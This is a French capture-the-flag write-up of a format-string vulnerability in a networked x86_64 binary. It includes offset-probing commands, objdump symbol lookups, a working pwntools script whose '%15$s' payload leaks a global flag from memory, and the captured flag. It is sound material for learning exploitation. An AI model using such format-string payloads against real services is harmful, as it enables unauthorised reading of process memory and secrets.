# Le port autonome

- Catégorie : pwn
- Points : 150

## L'énoncé

Binaire ELF x86_64 non-strippé `conakry` via `nc <ip> <port>` : `printf(buf)` sans format littéral.

## Ce que j'ai fait

1. `printf(buf)` est une format string ; `g_flag` (0x4040a0) contient le vrai flag, `g_flag_decoy` est un leurre à ignorer.
2. Sondage `%1$p` → `%14$p` : les 8 premiers octets de l'entrée sont l'argument 14, les suivants l'argument 15.
3. Mettre le format `%15$s` en premier et l'adresse de `g_flag` en second (l'adresse en tête tronquerait la chaîne au premier `\0`).

## Ce que j'ai tapé

```bash
printf 'AAAAAAAA.%%1$p.%%2$p.%%3$p...%%14$p\n' | nc <ip> <port>
...0x4141414141414141  (%14$p)

objdump -d conakry | grep -A3 printf

objdump -t conakry | grep g_flag
00000000004040a0 g g_flag
00000000004040e0 g g_flag_decoy
```

## Le script

```python
from pwn import *
context.log_level = 'error'

io = remote('<ip>', <port>)
io.recvuntil(b':')

fmt = b'%15$s'.ljust(8, b'\x00')
payload = fmt + p64(0x4040a0)

io.sendline(payload)
print(io.recvall(timeout=4).decode(errors='replace'))
```

## Fausses pistes

Adresse cible (avec octets nuls) placée avant `%N$s` : la chaîne de format est tronquée au premier `\0`, le spécificateur n'est jamais interprété.

## Ce que j'en retiens

J'ai d'abord repéré les offsets positionnels, puis placé le format avant l'adresse contenant des octets nuls dans le buffer.


## Flag

```
GN{b03ae129e1399d76d0f8891fb2f0d649}
```

---

Katagiri
